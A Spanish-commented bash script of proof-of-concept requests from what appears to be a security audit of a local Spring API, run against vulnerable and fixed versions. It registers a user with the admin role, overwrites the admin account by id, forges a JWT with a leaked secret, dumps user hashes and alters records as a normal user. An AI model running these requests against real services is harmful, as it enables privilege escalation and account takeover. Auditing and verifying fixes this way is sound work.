#!/usr/bin/env bash
# Pruebas de concepto de la auditoría.
# Ejecutar con la API arrancada en localhost:8080.
#   1) Contra la versión vulnerable (git checkout v1-vulnerable): todo debería FUNCIONAR (= vulnerable).
#   2) Contra la versión corregida (main): todo debería FALLAR (= corregido).
# Guarda la salida de cada ejecución para el informe:
#   ./poc/poc.sh | tee poc/resultado-v1.txt     (versión vulnerable)
#   ./poc/poc.sh | tee poc/resultado-main.txt   (versión corregida)

API="http://localhost:8080"

titulo() { echo; echo "=================================================="; echo "$1"; echo "=================================================="; }
token_de() { sed -E 's/.*"token":"([^"]+)".*/\1/'; }

titulo "BASE: usuario normal (pepe2) -> registro, login y acceso a zona admin (debe ser 403)"
curl -s -i -X POST "$API/auth/addNewUser" -H "Content-Type: application/json" \
  -d '{"username":"pepe2","password":"pepe123","email":"pepe2@test.com","roles":"ROLE_USER"}' | head -1
TOKEN_USER=$(curl -s -X POST "$API/auth/login" -H "Content-Type: application/json" \
  -d '{"username":"pepe2","password":"pepe123"}' | token_de)
curl -s -i "$API/auth/admin/adminProfile" -H "Authorization: Bearer $TOKEN_USER" | head -1

titulo "HALLAZGO 1a: registro enviando el rol de administrador"
curl -s -i -X POST "$API/auth/addNewUser" -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"hacker123","email":"hacker@test.com","roles":"ROLE_ADMIN"}'
echo
TOKEN_HACKER=$(curl -s -X POST "$API/auth/login" -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"hacker123"}' | token_de)
echo "--> acceso a zona admin con el usuario hacker:"
curl -s -i "$API/auth/admin/adminProfile" -H "Authorization: Bearer $TOKEN_HACKER"
echo

titulo "HALLAZGO 1b: registro con el id del admin (2001) -> sobrescribir su cuenta"
curl -s -i -X POST "$API/auth/addNewUser" -H "Content-Type: application/json" \
  -d '{"id":2001,"username":"admin","password":"tomada123","email":"x@test.com","roles":"ROLE_ADMIN"}'
echo
echo "--> login como admin con la contraseña que acabamos de poner:"
curl -s -i -X POST "$API/auth/login" -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"tomada123"}'
echo

titulo "HALLAZGO 2: token falsificado con el secreto publicado en GitHub (sin contraseña)"
FORGED=$(python poc/forge_jwt.py admin 2>/dev/null || python3 poc/forge_jwt.py admin)
echo "Token falsificado: $FORGED"
curl -s -i "$API/auth/admin/adminProfile" -H "Authorization: Bearer $FORGED"
echo

titulo "HALLAZGO 3: listado de usuarios (con hashes) expuesto por Spring Data REST"
curl -s -i "$API/api/rest/users" -H "Authorization: Bearer $TOKEN_USER" | head -40
echo

titulo "HALLAZGO 4: un usuario normal modifica y crea datos de la API"
echo "--> modificar la persona 1 (PATCH):"
curl -s -i -X PATCH "$API/api/rest/personas/1" -H "Authorization: Bearer $TOKEN_USER" \
  -H "Content-Type: application/json" -d '{"nombre":"Hackeado"}' | head -1
echo "--> crear una persona nueva (POST):"
curl -s -i -X POST "$API/api/rest/personas" -H "Authorization: Bearer $TOKEN_USER" \
  -H "Content-Type: application/json" -d '{"nombre":"Intruso","apellidos":"Sin Permiso"}' | head -1
echo "--> comprobar la persona 1 (GET):"
curl -s "$API/api/rest/personas/1" -H "Authorization: Bearer $TOKEN_USER" | head -5

titulo "HALLAZGO 5: token basura -> 403 vacío (vulnerable) / 401 (corregido)"
curl -s -i "$API/auth/user/userProfile" -H "Authorization: Bearer esto.no.esuntoken" | head -1
